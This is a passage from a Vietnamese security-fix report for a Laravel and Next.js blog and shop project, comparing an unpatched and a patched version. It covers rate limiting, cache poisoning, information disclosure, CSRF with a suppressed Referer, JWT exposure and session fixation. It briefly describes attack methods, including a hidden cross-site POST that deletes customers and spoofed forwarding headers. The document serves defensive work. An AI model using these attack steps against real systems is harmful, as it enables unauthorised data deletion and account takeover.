* **Ở V0 (Upload & Xem ảnh):** Nhận file bất kỳ $\rightarrow$ Lưu thẳng vào MongoDB; khi xem ảnh `/api/images/[id]` nếu chưa có trong DB thì ghép thẳng `id` vào đường dẫn ổ cứng và đọc trả về.
* **Ở V2:**
  * **Khi Upload:** Kiểm tra Rate Limit (20 lần/phút) $\rightarrow$ Kiểm tra API Key $\rightarrow$ Kiểm tra dung lượng $\le 3\text{MB}$ $\rightarrow$ Kiểm tra **Magic Bytes nhị phân** (chỉ nhận JPG, PNG, WEBP thật) $\rightarrow$ Làm sạch tên file $\rightarrow$ Lưu vào MongoDB.
  * **Khi Xem ảnh:** Kiểm tra Rate Limit (120 lần/phút) $\rightarrow$ Kiểm tra `path.basename(id) === id` $\rightarrow$ Chỉ đọc từ thư mục `public/images/` nếu tên file khớp hoàn toàn Regex ảnh an toàn và nằm trong `baseDir` $\rightarrow$ Trả về kèm header khóa thực thi script (`CSP sandbox` & `nosniff`).

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`blog-api/app/api/upload/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/upload/route.js):**
  * **Nội dung thay đổi:** Bổ sung `#region Cấu hình Giới hạn Kích thước & Kiểm định Chữ ký Nhị phân (Magic Bytes Inspection)` với hàm `detectMimeFromMagicBytes(buffer)`. Kiểm tra cả trường hợp gửi `multipart/form-data` lẫn chuỗi JSON Base64.
  * **Lý do:** Ngăn chặn triệt để việc tải lên file quá 3MB hoặc file giả mạo định dạng ảnh để chèn mã độc XSS.
* **[`blog-api/app/api/images/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/images/%5Bid%5D/route.js):**
  * **Nội dung thay đổi:** Bổ sung `#region Cấu hình Danh sách Trắng Định dạng Ảnh & Chống Path Traversal` và `#region API Phục vụ Hình ảnh An toàn từ MongoDB & Thư mục Tĩnh (GET /api/images/[id])`. Thêm kiểm tra `SAFE_IMAGE_FILENAME_REGEX`, kiểm tra `resolvedCandidate.startsWith(baseDir + path.sep)`, hàm `ALLOWED_MIME_TYPES_OUTPUT()` và header `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox`.
  * **Lý do:** Vá triệt để lỗ hổng đọc file tùy ý (Path Traversal) qua `fs.readFileSync()` và đảm bảo trình duyệt không bao giờ thực thi mã kịch bản khi mở trực tiếp link ảnh.
* **[`blog-api/models/BlogImage.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogImage.js):**
  * **Nội dung thay đổi:** Thêm ràng buộc `enum: ['image/jpeg', 'image/png', 'image/webp', 'image/gif']` cho `contentType` và `max: 3145728` (3MB) cho `size`.
  * **Lý do:** Đảm bảo không một bản ghi ảnh SVG hay file quá 3MB nào có thể lọt vào Collection `BlogImage`.

---

## Vấn Đề 5: Cạn Kiệt Kết Nối MongoDB, DoS & Giả Mạo IP Rate Limit (Connection Exhaustion & IP Spoofing)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>• Cấu hình Mongoose mặc định không giới hạn số lượng kết nối tối đa cho mỗi container Serverless.<br>• Không có bất kỳ cơ chế giới hạn tần suất gọi API (Rate Limiting) nào.<br>• In trực tiếp chuỗi `MONGODB_URI` (chứa tài khoản/mật khẩu DB) ra `console.log`. | **Phương pháp giải quyết ở V2:**<br>• Tối ưu Connection Pool trong [`blog-api/lib/mongodb.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/mongodb.js): đặt `maxPoolSize: 10`, `minPoolSize: 1`, `maxIdleTimeMS: 30000`, tích hợp Circuit Breaker 20s và ẩn `MONGODB_URI` khỏi log.<br>• Xây dựng [`blog-api/lib/rateLimit.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/rateLimit.js) với hàm `extractClientIp()` (ưu tiên header xác thực từ hạ tầng Vercel/Cloudflare) và hàm `enforceMemoryCap()` áp dụng thuật toán **FIFO Eviction** giới hạn cứng 2000 IP.<br>• Kích hoạt Rate Limit trên **toàn bộ 6 route API**. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **Connection Pool Exhaustion:** Gửi hàng ngàn request đồng thời khiến Vercel scale-out hàng chục container, làm tràn giới hạn 100-500 connections của MongoDB Atlas (`Too many connections`).<br>• **IP Spoofing & RAM Exhaustion:** Gửi liên tục request kèm header giả `X-Forwarded-For: <random_ip>` để vượt qua bộ đếm IP thông thường và làm tràn bộ nhớ RAM. | **Cách V2 ngăn chặn:**<br>• Mỗi container Serverless chỉ được mở tối đa 10 kết nối và tự đóng kết nối nhàn rỗi sau 30 giây.<br>• `extractClientIp()` ưu tiên đọc `x-vercel-forwarded-for` / `cf-connecting-ip` và lấy IP cuối cùng do Proxy ghi nhận thay vì phần tử đầu tiên do client tự chèn.<br>• Khi bộ nhớ Map đạt 2000 mục, `enforceMemoryCap()` tự động xóa các IP hết hạn và giải phóng 20% bản ghi cũ nhất (FIFO), ngăn chặn hoàn toàn nguy cơ tràn RAM và trả về `429 Too Many Requests` kèm header `Retry-After`. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao dùng In-Memory Map có FIFO Eviction + Connection Pool Cap?** Giải pháp này hoạt động tức thì ngay trong bộ nhớ Node.js với độ trễ $0\text{ms}$, không tốn thêm chi phí thuê dịch vụ Redis bên ngoài và bảo vệ đồng thời cả bộ nhớ RAM của Serverless Function lẫn giới hạn kết nối của MongoDB Atlas.<br>• **Tính chất:** Giải pháp **lâu dài và tối ưu chi phí vận hành**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Request đến $\rightarrow$ Không kiểm tra tần suất $\rightarrow$ Mở kết nối MongoDB không giới hạn $\rightarrow$ Dễ bị nghẽn kết nối và treo DB.
* **Ở V2:** Request đến $\rightarrow$ `checkRateLimit()` trích xuất IP an toàn & kiểm tra ngưỡng (80 req/phút cho GET bài viết, 120 req/phút cho ảnh, 30 req/phút cho POST/PUT/DELETE, 20 req/phút cho Upload, 5 req/phút cho Seed) $\rightarrow$ Nếu vượt ngưỡng trả về `429` ngay lập tức $\rightarrow$ Nếu hợp lệ, tái sử dụng kết nối ấm trong Pool (`maxPoolSize: 10`).

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`blog-api/lib/rateLimit.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/rateLimit.js) *(Thêm mới)*:**
  * **Nội dung thay đổi:** Chia thành 2 phân vùng `#region Cấu hình Bộ nhớ Lưu trữ Rate Limit & Chống Tràn RAM (FIFO Eviction)` và `#region Kiểm tra & Áp dụng Giới hạn Tần suất Gọi API (Rate Limiting Middleware)`. Viết các hàm `extractClientIp()`, `enforceMemoryCap()` và `checkRateLimit()` trả về kèm các HTTP Header chuẩn `Retry-After`, `X-RateLimit-Limit`, `X-RateLimit-Remaining`.
  * **Lý do:** Chặn đứng các đợt tấn công Flood/DDoS, cào dữ liệu tự động và ngăn chặn kỹ thuật giả mạo IP làm tràn bộ nhớ.
* **[`blog-api/lib/mongodb.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/mongodb.js):**
  * **Nội dung thay đổi:** Tổ chức thành 3 phân vùng `#region`; thêm `maxPoolSize: 10`, `minPoolSize: 1`, `socketTimeoutMS: 20000`, `maxIdleTimeMS: 30000`; xóa biến `MONGODB_URI` khỏi câu lệnh `console.log('[MongoDB] Connected successfully...')`.
  * **Lý do:** Giữ số lượng kết nối tới MongoDB Atlas luôn trong ngưỡng an toàn và không để lộ mật khẩu Database trong nhật ký hoạt động (Vercel Runtime Logs).

---

## Vấn Đề 6: Đầu Độc Bộ Nhớ Đệm Laravel & Xóa Nhầm Cache Hệ Thống (Cache Poisoning & Cache Versioning)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>• Laravel tin tưởng 100% dữ liệu JSON nhận về từ API và ghi thẳng vào `Cache::put()` trong 60 giây mà không kiểm tra cấu trúc.<br>• Hàm `XoaCacheBlog()` gọi `Cache::flush()` mỗi khi thêm/sửa/xóa bài viết, làm xóa trắng **toàn bộ cache của cả hệ thống Laravel** (bao gồm cả bộ đếm `RateLimiter` của API đăng nhập!). | **Phương pháp giải quyết ở V2:**<br>• Kiểm định chặt chẽ cấu trúc từng bài viết qua hàm [`BlogService::isValidPostObject()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php#L735) (kiểm tra kiểu dữ liệu, độ dài `title` $\le 300$, định dạng `slug` không chứa ký tự HTML, độ dài `content` $\le 200.000$) trước khi lưu vào Cache.<br>• **Thay thế hoàn toàn `Cache::flush()` bằng cơ chế Cache Versioning (`getCacheVersion()`)**: Sử dụng khóa phiên bản `kkm_blog_cache_version` gắn vào tên khóa cache (`kkm_blog_v{ver}_posts_...` và `kkm_blog_v{ver}_detail_...`). |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Khi API gặp sự cố hoặc trả về dữ liệu lỗi/rỗng, Laravel lưu dữ liệu hỏng vào Cache suốt 60 giây, gây vỡ giao diện hoặc lỗi 500 trên trang Blog cho toàn bộ khách hàng.<br>• Lợi dụng lúc Admin cập nhật bài viết (`Cache::flush()`) để xóa bộ đếm giới hạn đăng nhập sai (`RateLimitApi`), mở đường cho tấn công Brute-force mật khẩu. | **Cách V2 ngăn chặn:**<br>• Mọi bản ghi thiếu `title`/`slug` hoặc sai định dạng đều bị `isValidPostObject()` loại bỏ; nếu dữ liệu trả về không hợp lệ, hệ thống không ghi cache bẩn mà tự động chuyển về 5 bài viết mẫu tĩnh an toàn (`getStaticBlogPosts()`).<br>• Khi thêm/sửa/xóa bài viết, `XoaCacheBlog()` chỉ tăng số nguyên `kkm_blog_cache_version` lên $+1$. Toàn bộ bài viết lập tức chuyển sang đọc khóa cache phiên bản mới trong khi bộ đếm `RateLimiter` và các cache khác của Laravel được bảo toàn 100%. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao phải dùng Cache Versioning thay vì `Cache::flush()` hay `Cache::tags()`?** Vì dự án cấu hình `CACHE_STORE=file` (File Cache Driver của Laravel không hỗ trợ `Cache::tags()`), còn `Cache::flush()` lại xóa nhầm toàn bộ dữ liệu hệ thống. **Cache Versioning** là mẫu thiết kế (Design Pattern) chuẩn mực nhất, hoạt động với độ phức tạp $O(1)$ trên mọi loại Cache Driver (`file`, `database`, `redis`).<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn kiến trúc Laravel**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:**
  * *Khi đọc:* Gọi API $\rightarrow$ Nhận JSON $\rightarrow$ Lưu thẳng vào `Cache::put()` $\rightarrow$ Nếu dữ liệu lỗi thì vỡ giao diện suốt 60s.
  * *Khi xóa cache:* Gọi `Cache::flush()` $\rightarrow$ Xóa sạch toàn bộ cache của cả website.
* **Ở V2:**
  * *Khi đọc:* Lấy version hiện tại `$ver = $this->getCacheVersion()` $\rightarrow$ Kiểm tra khóa `kkm_blog_v{$ver}_...` $\rightarrow$ Nếu chưa có, gọi API và lọc qua `isValidPostObject()`: chỉ lưu vào Cache khi dữ liệu đạt chuẩn 100%, ngược lại dùng dữ liệu mẫu tĩnh dự phòng.
  * *Khi làm mới cache:* Gọi `XoaCacheBlog()` $\rightarrow$ Tăng `kkm_blog_cache_version` từ `v1` lên `v2` $\rightarrow$ Làm mới cache Blog tức thì mà không ảnh hưởng tới bất kỳ phân hệ nào khác.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Services/BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php):**
  * **Nội dung thay đổi:**
    1. Trong `#region Cấu hình API, Xác thực Server-to-Server & Quản lý Cache Versioning`: Thêm hàm `getCacheVersion(): int` và viết lại hàm `XoaCacheBlog(): void` sử dụng `Cache::put('kkm_blog_cache_version', $nextVersion, 86400 * 30)`.
    2. Trong `#region Truy vấn, Tìm kiếm & Kiểm định Toàn vẹn Dữ liệu Bài viết (Chống Cache Poisoning)`: Thêm hàm `isValidPostObject(mixed $item): bool` và cập nhật `DanhSachBaiViet()`, `ChiTietBaiViet()`, `fetchDanhSachBaiViet()`, `fetchChiTietBaiViet()`.
  * **Lý do:** Đảm bảo tính toàn vẹn của dữ liệu hiển thị cho khách hàng và cách ly hoàn toàn vùng nhớ đệm của Blog khỏi vùng nhớ đệm bảo mật (Rate Limiter) của Laravel.

---

## Vấn Đề 7: Lộ Đường Dẫn API Trên F12, Lộ Cấu Trúc DB & Lỗi CORS (Information Disclosure & Image Proxy)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. **Lộ URL API Backend trên HTML (F12):** Thẻ `<img>` trên web hiển thị trực tiếp `src="https://kkm-hazel.vercel.app/api/images/kkm_prod_1.jpg"`, phơi bày địa chỉ máy chủ API Vercel cho bất kỳ ai bấm F12 Inspect.<br>2. **Lộ thông tin kỹ thuật:** JSON trả về nguyên bản `_id`, `__v`, header `X-Powered-By: Next.js` và in trực tiếp `error.message` khi lỗi 500.<br>3. **CORS mở tự do.** | **Phương pháp giải quyết ở V2:**<br>1. **Xây dựng Laravel Image Proxy (`/blog/images/{filename}`) & Local Asset Resolution:** Cập nhật [`BlogService::getImageUrl()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php#L535), [`formatBlogContent()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php#L636), [`BlogController::serveImage()`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/BlogController.php#L98) và [`routes/web.php`](file:///c:/xampp/htdocs/kkm_clean/routes/web.php#L20) để mọi ảnh trên web luôn hiển thị dưới tên miền nội bộ của Laravel (`http://localhost:8080/images/...` hoặc `http://localhost:8080/blog/images/...`).<br>2. **Ẩn `_id`, `__v` & `error.message`:** Lọc sạch trong Mongoose Schema, `memoryStore.js`, `BlogService.php` và đóng toàn bộ `error.message` ở mã lỗi 500.<br>3. **Chuẩn hóa CORS & Security Headers** trong [`blog-api/next.config.mjs`](file:///c:/xampp/htdocs/kkm_clean/blog-api/next.config.mjs). |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Kẻ tấn công chỉ cần mở trang Blog, bấm **F12 (Inspect Element)** nhìn vào thẻ `<img>` là thấy ngay địa chỉ máy chủ Backend `https://kkm-hazel.vercel.app/api/...` $\rightarrow$ Từ đó đi vòng qua Laravel để tấn công trực tiếp vào `/api/posts`, `/api/upload`, `/api/seed`.<br>• Gửi dữ liệu dị dạng gây lỗi 500 để đọc `error.message` và biết cấu trúc bảng Mongoose. | **Cách V2 ngăn chặn:**<br>• **Ẩn 100% URL Vercel khỏi F12:** Khi bấm F12 trên trình duyệt, toàn bộ thẻ `<img>` chỉ hiển thị đường dẫn nội bộ của Laravel (`http://localhost:8080/images/kkm_prod_1.jpg` hoặc `/blog/images/...`). Nếu là ảnh mới lưu trên MongoDB, Laravel đứng ở tầng Backend tải ngầm về (có cache 10 phút) rồi trả về trình duyệt.<br>• Phản hồi JSON hoàn toàn sạch bóng `_id`, `__v`, `X-Powered-By` và không bao giờ tiết lộ `error.message` nội bộ ra ngoài. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao phải dùng Laravel Image Proxy kết hợp Local Asset thay vì để trình duyệt gọi thẳng sang Vercel?**<br>  1. **Bảo mật (Zero Backend Exposure):** Che giấu hoàn toàn địa chỉ máy chủ API Vercel trước công chúng, biến kiến trúc thành **API Gateway thực thụ**.<br>  2. **Hiệu năng vượt trội:** Với các ảnh có sẵn trong `public/images/`, trình duyệt tải trực tiếp từ máy chủ web với tốc độ $0\text{ms}$ mà không tốn băng thông hay kết nối MongoDB của Vercel.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn kiến trúc Microservice Gateway**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** `BlogService::getImageUrl()` ghép trực tiếp `https://kkm-hazel.vercel.app/api/images/kkm_prod_1.jpg` vào thẻ `<img>` $\rightarrow$ Trình duyệt gọi thẳng lên Vercel $\rightarrow$ Lộ toàn bộ URL API trên tab Elements và Network của F12.
* **Ở V2:**
  * Nếu ảnh có sẵn trong `public/images/kkm_prod_1.jpg`: `getImageUrl()` và `formatBlogContent()` trả về `http://localhost:8080/images/kkm_prod_1.jpg` (phục vụ nội bộ tức thì).
  * Nếu là ảnh mới do Admin upload lên MongoDB: Trả về `http://localhost:8080/blog/images/{id}` $\rightarrow$ `BlogController::serveImage()` gọi `BlogService::LayAnhTuApi()` lấy ảnh ngầm Server-to-Server (lưu đệm Cache 10 phút) rồi trả về cho trình duyệt $\rightarrow$ **Ẩn tuyệt đối URL Vercel**.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`routes/web.php`](file:///c:/xampp/htdocs/kkm_clean/routes/web.php):**
  * **Nội dung thay đổi:** Trong `#region Blog & Làm Đẹp (Tích hợp Image Proxy ẩn URL API Backend)`, thêm route `Route::get('/blog/images/{filename}', [BlogController::class, 'serveImage'])->where('filename', '[a-zA-Z0-9_\-\.]+')->name('blog.image')`.
  * **Lý do:** Tạo đường dẫn nội bộ trên Laravel để tiếp nhận yêu cầu tải ảnh thay cho đường dẫn trực tiếp của Vercel.
* **[`app/Http/Controllers/BlogController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/BlogController.php):**
  * **Nội dung thay đổi:** Thêm `#region Proxy Phục vụ Hình ảnh Blog (Ẩn 100% URL API Backend khỏi F12 Trình duyệt)` với hàm `serveImage(string $filename)`.
  * **Lý do:** Kiểm tra file ảnh tĩnh nội bộ trước, nếu chưa có mới gọi ngầm sang Blog API lấy dữ liệu nhị phân và trả về kèm header bảo mật `X-Content-Type-Options: nosniff` và `Content-Security-Policy: default-src 'none'; sandbox`.
* **[`app/Services/BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php):**
  * **Nội dung thay đổi:** Trong `#region Image Proxy & Chuẩn hóa Đường dẫn Ảnh (Ẩn 100% URL Backend API khỏi Trình duyệt)`, viết lại `getImageUrl()`, `formatBlogContent()` và bổ sung hàm `LayAnhTuApi(string $identifier)`.
  * **Lý do:** Tự động chuyển đổi mọi đường dẫn `/api/images/...` (dù nằm ở ảnh bìa hay nằm sâu trong nội dung HTML của bài viết) sang đường dẫn nội bộ của Laravel.
* **[`blog-api/next.config.mjs`](file:///c:/xampp/htdocs/kkm_clean/blog-api/next.config.mjs) *(Thêm mới)*:**
  * **Nội dung thay đổi:** Đặt trong `#region Cấu hình Bảo mật HTTP Headers & Chính sách CORS (Chống Rò rỉ Thông tin & Clickjacking)`. Tắt `poweredByHeader: false`, thiết lập `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `Referrer-Policy`, `Permissions-Policy` và chỉ bật `Access-Control-Allow-Credentials: true` khi `ALLOWED_ORIGIN` khác `*`.
  * **Lý do:** Giấu thông tin framework Next.js và tuân thủ đúng đặc tả bảo mật CORS của W3C.
* **[`blog-api/models/BlogPost.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogPost.js), [`blog-api/models/BlogImage.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogImage.js) & [`blog-api/lib/memoryStore.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/memoryStore.js):**
  * **Nội dung thay đổi:** Cấu hình `toJSON.transform` và `sanitizePostOutput()` tự động chuyển `_id` thành `id` và xóa bỏ `_id`, `__v`.
  * **Lý do:** Không để lộ cấu trúc lưu trữ nội bộ của Mongoose/MongoDB ở cả chế độ Online lẫn chế độ dự phòng `memoryStore`.

---

## Vấn Đề 8 (Mở Rộng - KKM-SEC-03): Lỗ Hổng Cross-Origin CSRF Trên `/api` (Kể Cả Khi Ẩn Referer) & Lộ JWT Token Qua URL Query String

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. Trong [`bootstrap/app.php`](file:///c:/xampp/htdocs/kkm_clean/bootstrap/app.php#L15), middleware CSRF được tắt cho đường dẫn `['api', 'api/*', 'api*']`. Tuy nhiên [`TokenSecurityService::resolveAuthenticatedUser()`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php) lại cho phép tự động fallback sang **PHP Session Cookie (`session_admin` / `session_user`)** mà không kiểm tra nguồn gốc xuất phát của request.<br>2. Hàm `extractTokenFromRequest()` chấp nhận đọc token qua `$request->input('auth_token')` (bao gồm cả tham số GET trên URL `?auth_token=eyJ...`). | **Phương pháp giải quyết ở V2:**<br>1. Bổ sung hàm **`isSameOriginSessionRequest(Request $request)`** trong [`TokenSecurityService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php#L137): kết hợp kiểm tra **Fetch Metadata Header `Sec-Fetch-Site` chuẩn W3C** (`same-origin` / `none`), đối chiếu `Origin` / `Referer` với `$request->getHost()`, kiểm tra `X-Requested-With`, và khóa chặt trên Production khi cả `Origin` lẫn `Referer` đều bị ẩn.<br>2. Sửa `extractTokenFromRequest()` chỉ đọc token từ Header (`Authorization: Bearer`, `X-Auth-Token`) hoặc POST body (`$request->post('auth_token')`), **cấm hoàn toàn việc đọc từ URL Query String**. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **Cross-Site Request Forgery (CSRF) & Suppressed Referer (`KKM-SEC-03`):** Khi Admin đang đăng nhập trên trình duyệt và mở một trang web độc hại bên thứ ba (có thể kèm thẻ `<meta name="referrer" content="no-referrer">` để xóa `Referer`), trang web đó tự động gửi form ẩn `POST /api?action=admin_customer_delete&customer_id=...`. Trình duyệt tự đính kèm Session Cookie và thực thi xóa dữ liệu.<br>• **Token Exposure:** Truyền `?auth_token=...` trên URL khiến JWT bị lưu lại trong Server Access Logs, lịch sử trình duyệt và header `Referer`. | **Cách V2 ngăn chặn:**<br>• Trình duyệt hiện đại luôn tự động gắn `Sec-Fetch-Site: cross-site` vào form/request gửi từ domain lạ (bất kể có `<meta name="referrer" content="no-referrer">` hay không). `isSameOriginSessionRequest()` phát hiện `Sec-Fetch-Site !== 'same-origin'` hoặc khác `Origin`/`Referer` và từ chối quyền truy cập ngay lập tức (`403 Forbidden`).<br>• Mọi token truyền trên thanh địa chỉ URL (`?auth_token=...`) đều bị bỏ qua, buộc client phải truyền qua HTTP Header hoặc POST Body bảo mật. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao kết hợp cả `Sec-Fetch-Site`, `Origin`/`Referer` và `X-Requested-With`?** Vì chỉ kiểm tra `Origin`/`Referer` có thể bị lách qua nếu kẻ tấn công dùng `<meta name="referrer" content="no-referrer">`, trong khi `Sec-Fetch-Site` là Forbidden Request Header do chính trình duyệt gắn tự động ở tầng mạng và JavaScript/HTML không thể xóa hay làm giả.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn OWASP API Security & W3C Fetch Metadata**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Request tới `/api` $\rightarrow$ Không có Bearer Token $\rightarrow$ Lấy thẳng `session('admin_id')` thực hiện xóa đơn hàng/khách hàng bất kể request được gửi từ trang web nào.
* **Ở V2:** Request tới `/api` $\rightarrow$ Kiểm tra Bearer Token trong Header/POST Body $\rightarrow$ Nếu chuyển sang kiểm tra Session: gọi `isSameOriginSessionRequest()` kiểm tra `Sec-Fetch-Site` (`same-origin` / `none`) + đối chiếu `Origin`/`Referer` với Host hiện tại + kiểm tra `X-Requested-With` $\rightarrow$ Khác nguồn gốc hoặc ẩn nguồn gốc trên Production sẽ bị chặn ngay lập tức.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`app/Services/Security/TokenSecurityService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php):**
  * **Nội dung thay đổi:** Bổ sung `#region Phân giải Định danh Người dùng & Bảo vệ Chống Tấn công Cross-Origin CSRF trên /api (KKM-SEC-03)` (hàm `isSameOriginSessionRequest()`) và `#region Trích xuất Token An toàn (Chặn Rò rỉ Token qua URL Query String) & Mã hóa Base64Url` (thay `$request->input('auth_token')` bằng `$request->post('auth_token')`).
  * **Lý do:** Bảo vệ Quản trị viên và khách hàng khỏi các cuộc tấn công giả mạo yêu cầu liên trang (CSRF kể cả khi ẩn Referer) và ngăn chặn rò rỉ JWT trên URL.

---

## Vấn Đề 9 (Mở Rộng): Session Fixation Khi Đăng Nhập & JWT Token Không Thể Thu Hồi Khi Đăng Xuất

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. **Session Fixation:** Khi đăng nhập Khách hàng (`ApiDangNhap`) hoặc Admin (`DangNhapAdmin`), hệ thống ghi quyền trực tiếp vào Session hiện tại mà không tái tạo lại mã định danh phiên (`session()->regenerate()`).<br>2. **Unrevokable JWT:** Khi bấm Đăng xuất (`DangXuat` / `ApiDangXuat`), hệ thống chỉ xóa PHP Session, trong khi mã JWT đã cấp (hạn 7 ngày) vẫn còn nguyên hiệu lực. | **Phương pháp giải quyết ở V2:**<br>1. Gọi **`$request->session()->regenerate()`** ngay khi xác thực mật khẩu thành công tại [`AuthController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AuthController.php#L63) và [`AdminController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/AdminController.php#L94).<br>2. Xây dựng cơ chế **Thu hồi Token (Token Revocation Blacklist)** qua hàm `revokeToken()` và `isTokenRevoked()` trong [`TokenSecurityService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/Security/TokenSecurityService.php#L89): lưu mã định danh duy nhất `jti` của JWT vào Cache Blacklist khi đăng xuất và giảm thời hạn mặc định của Admin Token xuống 12 giờ. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **Session Fixation:** Kẻ tấn công gài sẵn một `laravel_session` ID biết trước cho nạn nhân; sau khi nạn nhân đăng nhập, kẻ tấn công dùng chính Session ID đó để chiếm quyền.<br>• **Dùng lại JWT sau khi Logout:** Nếu lộ chuỗi Bearer Token, dù Admin hay khách hàng đã bấm Đăng xuất trên web, kẻ tấn công vẫn tiếp tục dùng JWT đó để gọi API suốt 7 ngày tiếp theo. | **Cách V2 ngăn chặn:**<br>• Ngay khi đăng nhập thành công, Session ID cũ bị hủy bỏ và thay bằng Session ID mới hoàn toàn.<br>• Ngay khi bấm Đăng xuất, mã `jti` của Token được đưa vào `Cache::put('kkm_revoked_jwt_' . $jti, true, $remainingTtl)`. Mọi nỗ lực sử dụng lại JWT cũ sau khi đăng xuất đều bị `verifyToken()` từ chối ngay lập tức. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao thu hồi JWT qua Cache theo mã `jti` thay vì lưu toàn bộ Token vào Database MySQL?** Vì mỗi Token tạo ra trong `TokenSecurityService` đã có sẵn trường `'jti' => bin2hex(random_bytes(16))`. Lưu các `jti` bị thu hồi vào Cache (với TTL tự động hết hạn bằng thời gian sống còn lại của token) giúp kiểm tra siêu nhanh mà không cần tạo thêm bảng MySQL mới hay làm phình cơ sở dữ liệu.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn quản lý định danh và phiên làm việc**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Đăng nhập $\rightarrow$ Giữ nguyên Session ID cũ; Đăng xuất $\rightarrow$ Chỉ xóa Session, JWT vẫn sống 7 ngày.
